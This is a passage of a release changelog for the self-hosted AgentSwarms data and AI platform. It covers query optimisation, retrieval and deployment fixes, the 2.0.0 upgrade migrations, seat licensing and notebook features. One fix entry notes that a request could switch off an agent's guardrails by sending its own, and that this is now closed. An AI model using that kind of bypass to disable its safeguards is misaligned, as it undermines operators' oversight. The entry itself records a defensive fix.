  read, a function around a filtered column, a whole-table read, a sort with no LIMIT, NOT
  IN over a subquery, a date parsed out of text, and more). On request your default model
  rewrites the statement to read less without changing its answer, and the rewrite is
  checked on the same engine before you see it: refused, it says why; one that drops a
  function the answer depends on, such as lower(), is refused without running; on the
  Lakehouse it shows files and rows read before and after, and there and in your browser
  whether both returned the same number of rows. Plans and suggestions are kept with the
  query. ClickHouse queries now record the data they read.
- **Query history has its own retention.** 7 days unless an administrator chooses
  otherwise, from 1 to 90, under Admin → IAM → Settings → Data retention; it used to
  follow traces. An install's earlier choice carries over within the 90 days, and the
  queries it already holds keep the rule they were written under until an administrator
  applies the new one to them. The page says how long it keeps them.
- **A dashboard shows what each widget's query takes, and can use a faster one.**
  Performance in the dashboard's toolbar, or Query performance in a widget's menu, lists
  every widget that ran a query in the query history's window: its engine, how often it
  ran, its typical and slowest time, what it read and its tips, slowest first. Every
  query a dashboard runs now says which dashboard and widget it ran for: scheduled
  refreshes and sends, Refresh and parameters in the editor (in the browser too), live
  direct-query views and metric widgets; an alert's check counts for the dashboard as a
  whole. A widget opens on its plan, its tips and a faster version of its own SQL, which
  is checked by running both and comparing every row: the same columns, the same rows
  value for value, the same order when it sorts. Only then can it replace the widget's
  SQL, and a version of the dashboard is saved first so History or Undo brings the old
  SQL back. A rewrite that answers differently is sent back to the model once with how;
  Query history's faster version is sent back too when its row count differs. Metric
  widgets and SQL with parameters get tips and the plan. The builder lists the tips for a
  widget's SQL under its preview before it is saved, the BI agent writes a period as a
  range on the date column rather than year() or month() of it, and SELECT * over a
  subquery (the dashboard's own wrapper) is no longer tipped as reading every column.
- **A handbook page on query monitoring and optimisation.** Data & analytics → Query
  monitoring and optimisation walks from a total that looks too high to the query behind
  it: finding slow or costly queries, reading a plan, acting on the tips, a checked
  faster version, a dashboard's Performance, catching it in the builder, who sees what,
  how long it is kept, and what each message means, with screenshots of each step.
  Query history and the dashboard pages gained screenshots of the page, a plan, the
  panel and the builder's tip.

- **A handbook page on moving out of AgentSwarms.** Self-hosting → Moving out goes
  through taking everything out, to another install or away: what you own and where it
  is, how encryption by the storage and by the app each affect moving (and which secret
  opens what), the backup, the lakehouse in open formats (DuckDB in place, Iceberg,
  Delta Sharing), datasets, definitions, conversations, checking the copy with a restore
  drill, and deleting what is left, with screenshots of where each is found. It says
  plainly what does not come out on its own today: file storage is not in the backup,
  nothing exports decrypted, and some definitions have no export of their own.
- **The theme picker is in the top bar.** Beside the notifications on every page, with
  the same choices as Settings → Appearance; it used to be there and in the command
  palette only. Its menu is wider, so "AgentSwarms Native" and the hints are no longer
  cut off.

### Fixed

- **`smtp` on EKS** was accepted and passed nowhere, so no sign-in mail was sent.
- **A swarm's Input and Output nodes** no longer have a stray black box behind them.
- **The LangChain export notice** no longer appears on the agents and swarms
  pages.
- **What testers met deploying 2.0.0 on a real AWS account.** In the order they
  stop an install:
  - The NAT instances' network interface had an apostrophe in its description,
    which EC2 refuses, so nothing had a way out to the internet.
  - ECS on `t4g` hosts could not place its tasks: burstable types hold two,
    whatever their memory. `dev` and `xsmall` use `m6g.large`, a `t` type is
    refused at plan time.
  - Sign-in's schema stopped on `role "postgres" does not exist`: the database
    bootstrap creates one. storage-api refused the database's certificate: it is
    given Amazon's authority and checks it.
  - Services started before their way out, and ECS stopped trying. They wait for
    a NAT instance that forwards; a zone with no `t4g.nano` gets the next size;
    `redeploy` starts services ECS gave up on.
  - Every later plan replaced the Cloud Map services, which fails while tasks
    are registered; the database's parameter group changed on every plan.
  - The image copy failed on Windows, and the deploy task on a permission AWS had
    not caught up with.
  - The token of a session that has ended stayed good on RDS until it expired.
  - Single sign-on could not be set up: SAML is on, with a key made in AWS.
  A plan now warns when the account's EC2 quota is too small for the size, and the
  guide says what AWS holds back on a new account. The CI database check is now
  shaped like the RDS they used: its admin is not called `postgres`, and it
  answers TLS only.
- **Knowledge bases lost part of a large document.** One batch that met the
  database's statement timeout ended the indexing, and the part that was stored
  looked complete. Documents index in the background, in batches that get smaller
  when the database is slow, carry on after a restart, and say how many passages
  are in.
- **Answers about a large document came from the model's memory.** Three passages
  of a document reached the model, whatever its size; now the twelve best of the
  answer do (`KB_PASSAGES_PER_ANSWER`). Keyword search finds the rarer words of a
  whole sentence instead of needing every word, and has its own share of the
  places. A small collection beside a large one could come back empty; the vector
  search keeps looking. Re-ranking returned 404 without a word: it is asked at the
  address each provider answers, orders passages, and the chat says when it is off.
- **A setting, clause or part number named in a question is found.** Text search
  split `NOTEBOOK_EGRESS_MODE` into three ordinary words, and passages repeating them
  outranked the one with the name. It is now also searched whole
  (migration `20270107000000_kb_search_names.sql`).
- **The excerpt under an answer is the part it rests on**, not the first lines of
  the document's passages, and a document the answer did not cite says so.
- **Knowledge graph search needs a graph.** An agent whose knowledge bases have
  none was given the tool, and every search came back empty; the agent builder
  now says what is missing.
- **A request could switch off an agent's guardrails** by sending its own. They are
  added to the saved ones and can only make them stricter. Safety terms match
  whole words, so copying a file with `cp` is not refused.
- **A chat says when another model answered** than the one the agent names:
  withdrawn by its provider, not allowed, or without a key. Only the trace did.
- **Models the app names had been retired**, so a fresh install's first chat, the
  Lakehouse's Draft SQL and the Support Copilot example failed. The built-in
  default is `openrouter/anthropic/claude-haiku-5.5`, all of them come from one
  list, and a daily check compares it with the provider's. A provider's refusal is
  given in words, without its raw answer.
- **Notebooks said a server runtime was required** where the environment turned it
  on and the page's own switch was off.
- **Agents.** A connection is found whatever the case of its name. Web search with
  no key says it is not set up. An ontology query that is not valid is told which
  field, and a call that failed twice in the same words is not made again. An
  expired sign-in is a 401 and not "the agent could not be read".
- **On plain HTTP** the BI workspace and other screens stopped with
  `crypto.randomUUID is not a function`.
- Eight Lakehouse statements sent together could start four where three are
  allowed. The shared sample tables are there before anybody opens the Workbench.

- **A new column reaches a lakehouse table.** A pipeline appending or merging
  into a lakehouse table failed when its rows brought a column the table did
  not have (`does not have a column with name "coupon"`), under the default
  "evolve" schema policy that promises to load whatever arrives. Such a column
  is now added, nullable, in the same transaction as the rows; a "strict"
  target and a notebook's `lake.write` still refuse it. Found when a topic's
  registry schema gained an optional field.

- **A failed run's reason reads as its reason.** The run list and the Runs page
  showed a traceback's last line, which for an engine error is often a hint
  (`Did you mean: "customer"`); they now show the line naming the exception.
  The failure alert showed the start of the traceback; it now gives the reason.

- **Setting messages aside survives a moment's outage.** The post of
  quarantined messages is tried again on a 5xx answer or no answer, and a
  platform that could not look the run up says so (503 with the reason)
  instead of answering "not a pipeline run".

- **A stream batch keeps every field any message had.** A Kafka, Kinesis or
  Pub/Sub batch took its columns from its first message, so a field only later
  messages carried (a new schema version's, a key added upstream) was dropped
  from the whole batch without a word.

- **A quiet stream run no longer reads as schema drift.** A storage or database
  target set to warn or strict checked an empty batch like any other: strict
  stopped the run with every column "removed", and the metadata-only shape
  became the baseline, so the next real batch read as every column added. An
  empty batch is now neither checked nor recorded, and a continuous run moves
  its drift baseline after every tick instead of reporting one change on every
  tick until it rolled over.

- **The test suite's Python checks no longer time out under load.** Three tests
  run the generated Python in the sandbox's runtime image, each snippet in a
  container of its own. Starting one took 46 s idle and several minutes under
  the full suite, so in three of four full runs on one machine a snippet ran
  past its 300 s budget before Python began. The run now shares one container,
  started once in a `beforeAll` with a budget of its own; a snippet takes about
  5 s, and the container is removed when the run ends. See `docs/TESTING.md`.

- **With public sign-up off, an admin can add users again.** With Admin → IAM → Settings
  set to invite-only, Add user (with a password or by invite) and SCIM provisioning all
  failed, and Admin → IAM either blamed the licence ("No seat was free for this user",
  on an install with free seats) or showed Auth's bare `signups_disabled`. The sign-up
  policy was checked as the account was created, and Auth writes what marks it as
  admin-added or invited a moment later, in the same transaction, so every admin-added
  user looked like a stranger signing up. It is checked when the account's transaction
  commits now: users an admin adds, SCIM provisions or someone invites get in, and a
  stranger is refused as before. Add user says what refused a user instead of calling
  every refusal a missing seat, and the sign-up page says the instance is invite-only
  before anyone tries.

- **Dependency security fixes.** The SQL Server driver could be sent into an
  infinite loop by a server's packet size (tedious 20.4.1); the sanitizer behind
  diagrams had two template bypasses (DOMPurify 3.5.1); semver's range parser
  could be slowed (6.3.2, 7.8.6). Development tools moved past their own alerts:
  the dev server (Vite 7.3.8, critical when reachable on a network), cross-spawn,
  minimatch, glob, ws and engine.io. Two alerts stay, each with its reason in
  `docs/security/assessments/2026-12-18-dependencies.md`: their fixes are new
  major lines the packages that use them do not accept, and neither flaw is
  reachable from what the app does.

- **A notebook's first run waits for its kernel, and for its libraries.** On a busy
  server a kernel can take more than a minute to answer, and the page gave up after
  30 seconds ("The runtime took too long to start") while the kernel was still
  starting. It now waits up to 100 seconds and counts the wait ("Connecting to the
  kernel (35 s)"). The Libraries cell, which imports every library picked when the
  kernel starts, was held to the 120-second cell limit: with many libraries on a cold
  disk the imports took longer, the cell timed out and the cell that was pressed waited
  behind it. It now has 10 minutes, or the cell limit if that is longer, and only that
  first run gets it. The handbook says which libraries are slow to import.

- **The front page's footer shows again.** The silk behind the page was drawn over it,
  so the footer was there, and clickable, but could not be seen.

- **A workbook's totals land under their columns.** A total the plan named "Total
  Revenue" was skipped when the data called the column "TotalRevenue", without a word,
  and the sheet ended in a "Total" label with nothing beside it; a plan that named the
  column by its letter ("B") lost its totals the same way. Columns are now matched however
  they are spelled (case, spaces and punctuation aside) or by their letter, a total that still has
  no column to go under is named on the card, a total never overwrites the row's label,
  and a totals row with no totals left is not written. A whole-column range in a formula
  (=SUM(B:B)) is bounded to the data rows, so it no longer counts the totals row and shows
  twice the sum.
- **Visual BI draws charts for an agent whose data is a warehouse connection.** An agent
  whose SQL pick named a connection and no uploaded table, such as the Orders analyst on
  the Lakehouse, never got a chart: Visual BI looked only at uploaded datasets, found
  none, and the agent answered on its own with "a chart could not be generated". Visual
  BI in Agent Chat now answers from a connection the pick allows, the one whose tables
  the question names or else the first that has tables, through the same read-only
  warehouse query the workbench uses, and the chart remembers the connection. It never
  reads a connection the pick leaves out, and an embed's widget still reads uploaded
  tables only. A question that names an uploaded dataset the pick leaves out is left to
  the agent, rather than charted from some other table under that dataset's name. When
  the question names its tables, their text columns' values are read
  from a sample first, as an upload's are, so the analyst no longer guesses a filter
  value such as `status = 'completed'` and gets no rows; warehouses billed by what a
  query scans are never sampled.
- **Documents read what their agent may read.** The document planner was told only the
  tables an agent's SQL pick allows, but what it wrote ran over every dataset you have:
  asked for a workbook from saas_sales, an agent whose pick is the Lakehouse connection
  built one from saas_sales, and its own connection was never read. Workbook sheets and
  deck charts now refuse a dataset the pick leaves out, without putting another table in
  its place, and an agent whose pick is a connection gets its sheets and charts from it.
- **A workbook's computed columns point at the right data, and its card shows them.** A
  computed column whose formula named a column the data did not have, which happened
  whenever the analyst answered a sheet with its own column names, was written pointing
  at column A, so it computed from the first column's text. It is now left out, and the
  card says which column and why. The card's preview showed every computed column blank,
  having been drawn before any formula was computed, and printed every digit of a sum
  (123376.12259999999); it now shows each formula's value, and numbers as Excel's General
  format shows them (123376.1226).
- **A self-hosted install no longer calls itself a school.** Every page's default title,
  description, social preview and structured data were the hosted learning site's, so
  a mistyped address showed "AgentSwarms — The Hands-On School for Agentic AI". A page
  nothing matches is now titled "Page not found — AgentSwarms", the defaults describe a
  self-hosted data and AI platform, the sign-in page and the header's logo no longer say
  "school" or "learning", and social previews use the install's own image instead of an
  outside upload host.
- **A deleted account is signed out on every device.** Signed in on two
  devices with the account deleted on the first, the second stayed signed in
  with no data and opened the first-sign-in dialog asking for a name. Auth
  answers that browser's token with `user_not_found`, which the session check
  did not treat as the end of the session. It now signs the browser out and
  the sign-in page says "Your account was deleted". The check also runs as the
  app opens, not only after the first minute, and the first-sign-in dialog no
  longer opens on a profile it could not read or for an account Auth no longer
  knows.
- **Signing in with a deleted account's address says it was deleted.** It said
  "Invalid login credentials", as for a mistyped password. For the window an
  admin sets (30 days by default) the sign-in page now says when the account was
  deleted. An address that has an account again is not affected.
- **A deactivated (banned) account is signed out on every device**, as
  deactivating promised; it used to stay signed in until its token expired.
  Its sign-in page says it was deactivated, instead of "User is banned".

## 2.0.0 — 2026-12-17

AgentSwarms 2.0.0 brings seat licensing. An installation is free for the admin who
installs it, and a licence or a 30-day trial key adds users, on Admin → Licence;
an installation that already has other users keeps working as before for two months
from the upgrade, to get a key. Library pages become tables you scan, each opening with
a Start row of templates, and pages use the whole window. BI dashboards look like
reports, with a Theme that styles every tile at once, and the front page takes the
public site's look. Notebooks draw what a cell shows, read the lakehouse and your
connections in SQL cells, and gain an assistant that knows your data; agents in Agent
Chat ask before they guess. Generated documents follow the AgentSwarms theme and are
drawn by AgentSwarms' own renderer, without LibreOffice, and every bundled service is
now under a permissive licence. The lakehouse gains your own SQL functions, procedures,
remote functions and change feeds, uploads of up to 1 GB and table sheets of any size.
Monitoring opens on an Overview, with usage over time and service logs, and data
retention is set in one place. Read Upgrading before you move: 14 migrations to apply
in order, licensing to switch on in your deploy, and, if you keep lakehouse tables in
the bundled object store, one copy into its replacement.

### Upgrading

- **Apply migration `20261231000000_seat_licensing.sql`** (seat licensing).
  AgentSwarms is now free for one user, the root admin who installed it; a
  licence or a trial key adds users, on Admin → Licence. An installation that
  already has other users keeps working as before for two months from the
  upgrade, to get a key. Re-run the self-hosted installer, or re-apply the
  AWS Terraform or the Helm chart, so the deploy switches licensing on. A
  project on Supabase's hosted service needs one step, once: Authentication →
  Hooks → Customize Access Token (JWT) Claims → Postgres function, schema
  `public`, function `license_access_token_hook`. See docs/DEPLOYMENT.md,
  "Seat licensing".

- **Apply migration `20261218000000_notebook_title_max_length.sql`**. A
  notebook title is now at most 120 characters, as agent and swarm names
  are; a longer stored title is cut to 120.

- **Apply migration `20261219000000_lakehouse_upload_default.sql`** (R690).
  Before R550, saving Admin → Developer runtime stored every field it
  showed, so an install whose admin ever saved it kept the old 50 MB upload
  limit as if someone had chosen it, and uploads stayed refused above
  50 MB. The migration clears a stored 50, so the new default (1 GB, or
  `LAKEHOUSE_UPLOAD_MAX_MB`) applies; any other stored value stays. To keep
  50 MB, set it again under Admin → Developer runtime → Data platform.

- **Apply migration `20261220000000_lakehouse_statement_runs.sql`** (R699).
  It adds the table a long Query tab statement is followed through, and
  the two editor time limits under Admin → Developer runtime. Until it is
  applied, the Query tab runs each statement inside the request as before.

- **Apply migration `20261221010000_query_log_stopped.sql`** (R701). The
  query log may now record a statement as `cancelled` or `timeout`. Until
  it is applied, those are recorded as `error`, as before.

- **Apply migration `20261222000000_retention_rules.sql`** (observability,
  retention in one place). New records follow the new defaults: traces and
  runs 7 days, audit events 30 days, each up to a year. What the install
  already holds keeps the rule it was written under (traces were kept
  until deleted, audit events 365 days), so the upgrade deletes nothing; a
  window an admin had chosen stays. Admin → IAM → Settings → Data retention
  shows the earlier rule while such records remain, with a button to apply
  the current one to them. Until the migration is applied, the trace and
  audit purges skip and say which migration is missing.

- **Apply migration `20261230000000_conversation_waiting_on_user.sql`**
  (Agent Chat). It adds the flag behind the chat list's **Waiting on you**
  mark. Until it is applied, agents still ask their questions and no chat is
  marked.

- **Apply migration `20261229000000_lakehouse_remote_functions.sql`**
  (Lakehouse). It adds remote functions and the two admin settings for
  them. Until it is applied, the Remote tab says the migration is missing,
  and every statement runs as before. Remote functions stay off until an
  admin lists hosts (Admin → Developer runtime → Data platform → Remote
  function hosts, or the REMOTE_FUNCTION_HOSTS variable).

- **Apply migration `20261228000000_lakehouse_procedures.sql`** (Lakehouse).
  It adds procedures. Until it is applied, the Procedures tab says the
  migration is missing, and `CALL` says the same.

- **Apply migration `20261227000000_lakehouse_functions.sql`** (Lakehouse).
  It adds your own SQL functions. Until it is applied, the Functions dialog
  says the migration is missing, and every statement runs as before.

- **Apply migration `20261226000000_workflow_change_feed_triggers.sql`**
  (Workflows). It adds the change-feed trigger and its run trigger. Until it
  is applied, switching the trigger on says the migration is missing, and
  every other save works.

- **Apply migration `20261225010000_sql_models_kept_tables.sql`** (SQL
  Models). It allows the Incremental and History materializations and the
  keep-fresh schedule, and adds the columns they use. Existing models are
  unchanged. Until it is applied, saving a model with one of them is
  refused by the database.

- **Apply migration `20261224000000_lakehouse_change_feeds.sql`** (change
  feeds). It adds the table that records each change feed's owner, name and
  table. Until it is applied, `changes()` over a table works and a feed
  says the migration is missing.

- **Apply migration `20261223010000_audit_chain_earlier_gaps.sql`**. On an
  install that ran a short audit window, retention used to remove events
  between the answer evidence it held longer without recording them, and
  *Verify integrity* stopped at the first such gap: nothing written since was
  checked. It now counts those earlier gaps apart, says it cannot check them,
  and checks every link after them. Until it is applied, the check works as
  before.

- **The bundled object store is now SeaweedFS (Apache-2.0); copy your tables
  once.** It replaces SILO (AGPL-3.0) under the same service name (`minio`),
  port (9000) and keys, on a new volume. An install that kept lakehouse
  tables in the bundled store runs `bash scripts/migrate-object-store.sh`
  once after upgrading: it starts the old store on the old volume, copies
  every object across, checks each one byte for byte, and leaves the old
  volume as it was. On Kubernetes, apply
  `deploy/k8s/app/migrate-object-store.yaml`. An install whose lake is on its
  own object store (AWS S3, a LAN MinIO) has nothing to copy. The console on
  port 9001 is gone: the store has none.

- **The sandbox egress proxy is now Smokescreen (MIT).** It replaces squid
  (GPL-2.0) in the `notebook-egress` service, on the same port and the same
  allow-list. Three things behave differently:
  - A host listed by name is reached on any port; squid allowed 80, 443,
    9000 and 19000 only. A host listed by IP address keeps those four ports.
    On ECS and EKS the proxy's own network rules still let only those four out.
  - An entry on a public suffix covers only itself: `.github.io` or
    `.s3.eu-west-1.amazonaws.com` used to cover every site under it. List
    each site. The lakehouse bucket's own host is now added for you.
  - A refusal is HTTP 407 `Request rejected by proxy` and names the host,
    where squid answered 403 with a page that named nothing. Over plain HTTP
    some clients print it as `407 Proxy Authentication Required`; no
    credentials are involved, and an ETL run's error explanation says so.
  The Kubernetes manifest (`deploy/k8s/notebooks/notebook-runtime.yaml`) runs
  the same image on its ConfigMap; set `EGRESS_PROXY_IMAGE` for
  `scripts/setup-k8s.sh` if you publish images somewhere else.

- **Rebuild the notebook kernel and gateway images** (notebooks draw what
  they show). The kernel image gains matplotlib, seaborn, altair, plotly,
  polars and Streamlit, and starts kernels with `agentswarms_display`; the
  gateway passes the page tables, charts and figures. Pull the release's
  `notebook-runtime` and `notebook-gateway`, or rebuild them from
  `docker/notebook-runtime` and `services/notebook-gateway`. An older
  gateway still works with the new app, showing text only.

- **The Docker socket proxy is now socket-proxy (MIT).** It replaces the
  HAProxy-based image (GPL-2.0). Its rules are in
  `deploy/docker-proxy/rules.env`; `docker compose up -d` picks it up. If you
  run the app outside Compose with a hand-started proxy, start the new one
  with the command in DEPLOYMENT.md.

### Changed

- **The library pages are tables you scan, not card grids** (2026-12-17).
  Agent Builder, Agent Swarms, Workflows, Knowledge Base, Prompt Library,
  Skill Library, MCP Builder, ETL Pipelines, SQL Models, Semantic Layer,
  Enterprise Ontology, ML Models and the Developer workspace share one
  pattern: the page header, tabs for its sections, one filter row, and a
  table with the name first as the way in, a few quiet facts, the owner and
  the date, then the row's own actions in a menu. A builder or editor opens
  from the list and full width, with a way back that asks about unsaved
  edits; nothing opens by itself. Workflows now opens on the list rather
  than inside the first workflow's graph.
- **Metrics is a tab of the Semantic Layer.** The metric catalog (search by
  synonym, certification, data freshness, where each metric is used) sits
  beside the models it comes from. `/metrics` and links to a metric open
  the tab; the separate menu entry is gone.
- **BI Workspace projects show as a grid or a list.** Calmer thumbnails with
  the name and one line; a list view to sort by status, views and date; the
  choice is remembered in the browser. A search over projects, and the
  project actions in one menu.
- **Integrations is grouped**: Models, Data, Messaging, and Automation and
  ML, in a side list, rather than twelve tabs in a wrapping row.
- **Pages use the whole window.** Agent Swarms, Skill Library, BI
  Workspace, Sheets, Runs, Query history, Templates, Learn, Search, My
  work, Trash, Settings, Monitoring, Evaluations, the dataset page, the
  notebook editor and others no longer sit in a centred column with empty
  bands either side; they fill the window with even margins. Chat threads
  keep their reading width.
- **Libraries open with a Start row where people begin from a template**:
  BI Workspace, Agent Swarms, MCP Builder and ETL Pipelines show a blank
  start and their templates as tiles, each drawn for what it makes. ETL
  shows five patterns (incremental load with a watermark, medallion
  branch-out, SCD Type 2 history, orders-to-payments reconciliation, fuzzy
  contact dedupe) beside a blank pipeline. A row of up to four tiles shows
  only the ones that fit rather than wrapping one onto a line of its own.
- **The notebook and BI dashboard editors have one toolbar** under the
  title, its controls in groups, instead of a row of separate outlined
  buttons. In a narrow window the less-used controls keep only their icon,
  with the name on hover, so the bar stays on one line.
- **The front page takes the public site's look.** A silk backdrop under
  floating panels, in light and dark; a floating navigation bar; a hero
  worded for an install (Open dashboard, or Sign in, and Documentation, and
  the licence terms in one line); and a "Not just agents" panel linking each
  part of the platform to its chapter of the handbook. The Discord link,
  here and on the documentation home, is the current invite.
- **BI dashboards look like reports, not drawing boards.** Tiles are flat
  white panels with a hairline on a plain page instead of a dotted grid;
  titles are larger and no longer share their row with a chart-type icon; a
  KPI no longer repeats its title in capitals under it; gridlines are solid
  and lighter; resize corners show only on the tile under the pointer. Each
  tile's data age moved off its face: the words on hover beside its menu,
  and a small amber dot while the data is stale. The shared view fills the
  window like the editor.
- **Theme styles every tile at once.** Beside the canvas settings, the
  Theme dialog has Tiles (style, corners, spacing, tile colour, title size,
  weight, alignment and colour, a line under titles) and Charts (accent
  colour, a palette of Classic, Colour-blind safe, Vivid or Ocean, gridlines,
  KPI figures centred or left) with a live preview. A widget's own
  Appearance still wins. These apply on screen; a PDF keeps the standard
  look.
- **Lists read cleanly in a narrow window.** Dates such as "11 d ago" no
  longer break across lines, a column hidden on a narrow screen gives up
  its width instead of shifting the others, SQL Models puts a build's state
  and time on two lines, and the Integrations sections wrap instead of
  scrolling out of sight.
- **The AI Analyst's list of analysts is a quiet list** of names and their
  data, with Share, Change model or data, and Delete in a menu.
- **The licence banner words its dates in your time zone**, as the Licence
  page does, and reads again the moment a key is applied.

- **The public pages say what licensing is.** The Licence page no longer
  says "there is no seat count", About no longer promises "no per-seat
  pricing", and Architecture says the licence check is offline instead of
  that there is none: free for one user, a key for more, checked on your
  own server, nothing reported.

- **Notebooks draw what a cell shows.** Until now a cell's output was its
  text: a matplotlib figure read `<Figure size 640x480 with 1 Axes>`, an
  altair chart its repr, a DataFrame its printout. Now a pandas or polars
  frame is a sortable table with its row count, matplotlib and seaborn
  figures are images, altair charts are drawn from their Vega-Lite spec
  and plotly figures from their JSON, HTML appears in a frame that runs no
  script, and a cell's outputs keep the order it produced them, updating
  as a long cell runs. The kernel image now has matplotlib, seaborn,
  altair, plotly, polars and Streamlit ready, and a starting kernel says
  what it is waiting for instead of showing a bare spinner.

- **The AWS guide draws each deployment.** An architecture diagram per
  target (one machine, VMs, ECS, EKS), in AWS's own Architecture Icons and
  drawn from what each Terraform root builds, in the guide and the in-app
  docs, with the source in `deploy/aws/diagrams` to redraw them. Drawing them
  corrected the guide where it said more than the code: Valkey exists only
  on ECS at medium and large; on VMs every VM runs the scheduler under the
  database lease; on EKS the sandbox pods run in the app subnets, held in by
  NetworkPolicy, and only the control plane's logs reach CloudWatch.

- **Agents in Agent Chat ask before they guess.** When a request could
  reasonably mean different things and the answer would change the result,
  or before costly or hard-to-undo work, an agent may stop and ask one
  question, on a card with two to four suggested answers and the assumption
  it would otherwise make. Pick an answer, write your own, or tell it to go
  ahead; it never asks twice in a row, and never what the conversation, its
  memory or its tools can tell it. A chat waiting on an answer is marked
  **Waiting on you** in the list. Agent Builder → Model → **Clarifying
  questions** turns it off per agent. Only Agent Chat asks: scheduled runs,
  swarm steps, the API, Slack, Teams and embeds never do. An agent with no
  other tools still streams its answers as written, and a model without
  tool calling answers without asking.

- **Monitoring is under Observability, with a tab for each question.**
  Health (this replica and every service), Usage, Service logs, Traces,
  Swarm traces, Audit log and Stored data, in the order an incident asks
  them, instead of an Admin page that took scrolling past two screens of
  charts to reach the logs, and three more pages in the Observability group.
  Traces, Swarm traces and Audit log are everyone's and keep their addresses
  (`/traces`, `/analytics/observability`, `/audit`), so older links and
  bookmarks still open them, and search still finds Traces by its old name,
  Traces & Logs. Health, Usage, Service logs and Stored data stay superadmin
  only; anyone else asking for one is shown the Overview. Observability now
  lists Analytics, Monitoring and AI Budgets, and Admin lists IAM and
  Developer runtime. The tab is in the address (`/monitoring?tab=logs`), and
  the number of services needing attention is on the Health tab's label
  whichever machine tab is open. A machine tab keeps its filters, and the log
  lines paged back to, while another is looked at, and asks nothing while
  hidden. Health shows the four machine cards whenever the metrics store does
  not answer, not only on an install without one.
- **The bundled services are under permissive licences.** The object store,
  the sandbox egress proxy and the Docker socket proxy above, and in the
  document-rendering image: diagrams are rasterised by resvg (Apache-2.0 OR
  MIT) instead of CairoSVG (LGPL-3.0), and PDF pages by pypdfium2 (PDFium,
  BSD-3-Clause) instead of poppler's `pdftoppm` (GPL-2.0). The npm package
  `buffers`, which carries no licence, is gone: exceljs now gets unzipper
  0.12.5, which does not need it. lightningcss (MPL-2.0), a build tool, is
  removed from the app image after the build. LibreOffice (MPL-2.0) has left
  the document-rendering image too (below), so no bundled service is under a
  copyleft licence. ACKNOWLEDGEMENTS.md lists every licence.

- **Generated documents follow the AgentSwarms theme, and you can change it.**
  A **Theme** button beside the document buttons in Agent Chat chooses the
  look (AgentSwarms, Light or Dark) and the accent (teal, blue, purple, rose,
  amber, green, or any colour typed in), remembered in this browser, for
  decks, reports and workbooks in Fast and Deep mode. The model no longer
  picks a deck's colours (indigo by default). Each accent has its own chart
  colours, checked for colour-blind separation on light and dark slides.
- **A deck's words are written from its figures.** Once the charts hold real
  data, each data slide gets a title that states the finding, bullets that cite
  its figures and a key insight, and the deck opens with an executive summary.
  Every number in them is checked against the figures; a statement whose
  number cannot be traced is left out, and the card says how many were.
- **A slide whose figures could not be read says so.** It used to show the
  first rows of your first dataset instead (another dataset's records under
  "Monthly revenue trend"); scorecards showed dashes beside an invented
  "+12% vs prior year". The slide now keeps its text with a "FIGURE NOT
  AVAILABLE" line giving the reason (a model provider refusing for lack of
  credits is named as such), unfilled scorecards are left out, and no change
  appears beside a figure unless the data holds one. What could not be done
  stays on the document's card, not only in a toast. When the deck review drops
  a diagram, its points stay as the slide's bullets.
- **Workbooks no longer ship placeholders or invented tables.** A summary
  sheet's `{last}` placeholders are filled from the sheet they point at; a
  sheet whose query names a table that is not in your data is answered from
  your datasets by the BI analyst; a formula that still cannot be completed is
  left out and reported on the card.
- **Deck design.** Cards have small corners (they were nearly an inch round on
  large cards); a one-series bar chart is one colour, largest first; a trend's
  axis starts near its data; figures with units ("$3.0M") align right in
  tables; a long key insight is cut at a word, with an ellipsis.
- **The document renderer draws its own slides; LibreOffice is gone.** Deep
  mode's slide review and every deck's thumbnail come from a drawing of each
  slide made by the service itself (Pillow): text measured and wrapped as
  PowerPoint wraps it, shapes, pictures, tables and every chart type the
  renderer writes. Text that overflows its box is drawn past it, where the
  review can see it. A shrink-to-fit text box now carries its fitted size in
  the file, so PowerPoint opens it fitted instead of at full size until
  someone edits it. Workbooks keep each formula's value beside it, computed by
  the app's own spreadsheet engine, and ask Excel to recalculate on open. A
  report's and a workbook's thumbnail is the one the app draws from the plan.
  The image no longer carries LibreOffice (MPL-2.0) or pypdfium2.

### Added

- **Seat licensing: free for one user, a key for more.** The root admin, the
  `ADMIN_EMAIL` account, is free for good and never a seat; everyone else
  takes one, from when an admin adds them, or at their first sign-in through
  single sign-on, SCIM, Google, Apple or sign-up. A licence or 30-day trial
  key says how many seats and until when, and is made for one installation
  (its install ID). Keys are checked on your own server, with no call home,
  so an installation with no way out to the internet works the same.
  Admin → Licence shows where the installation stands, who holds a seat, the
  install ID with a request ready to send, and takes a pasted key;
  `AGENTSWARMS_LICENSE_KEY` applies one at deploy time. At the limit, adding
  someone is refused with what to do, and a new person's first sign-in and
  sign-up say there is no free seat. When a key ends, everyone but the root
  admin is refused within the hour; the admins are warned by a banner and a
  weekly email from 60 days before. Nothing is ever deleted or revoked: a
  renewal, a freed seat or a reactivation lets people straight back in to
  everything they had. Admin → IAM marks each user Root admin, Seat or No
  seat.

- **Notebooks: an assistant that knows your data.** Ask AI, in a
  notebook's toolbar, opens a panel that knows the lakehouse tables you may
  read and their columns, your connections, the notebook's cells and
  errors, and the frames in the running kernel. Ask for what the next cells
  should do and it answers with them, SQL, Python or notes, each with
  Insert and Insert and run; Fix with AI under a failed cell proposes the
  corrected cell. It runs on the instance's default model under your model
  rules and budget, and nothing it writes runs until you click.

- **Notebooks as workflow steps: parameters in, outputs out.** A cell that
  begins `# parameters` is replaced, in a workflow step, by the workflow's
  parameters (and in a published call by its inputs), typed like the
  defaults. `agentswarms.output(...)` records the run's outputs, which now
  show as the step's output in the run view. A run has what a cell has on
  the page: `display()` prints into the run's logs, and `!pip install`,
  `!cmd` and `%pip` lines run, where before they stopped a workflow step
  with a NameError or a SyntaxError. A `%` command that only means
  something on the page stops the run and names itself. The step's
  behaviour has tests of its own at last, run through the image's own
  batch runner.

- **The data notebook tour.** A sample notebook with all of the above, read
  from `examples/notebooks/data-notebook-tour.ipynb` in the repository: the
  notebook the work was tested with, run end to end in the kernel image by
  its test.

- **Notebooks: Streamlit in a cell.** With Streamlit picked, a Python cell
  that calls `st.*` runs as a Streamlit script through Streamlit's own
  runner in the kernel and draws in the notebook: text, metrics, tables,
  alerts, its charts (and altair, plotly and matplotlib ones), columns, tabs,
  expanders and a sidebar, with live widgets. Change a slider, a select or a
  text box and the script runs again with it, as an app does. The script
  reads the notebook's variables and leaves what it sets for later cells.
  A failed cell whose name a library defines (`pl` with Polars off) now says
  which library, with a button that picks it.

- **Notebooks: SQL cells, and the lakehouse and your connections from
  Python.** A SQL cell runs on the lakehouse, on one of your connections, or
  with DuckDB over the notebook's own frames; its result is a pandas frame
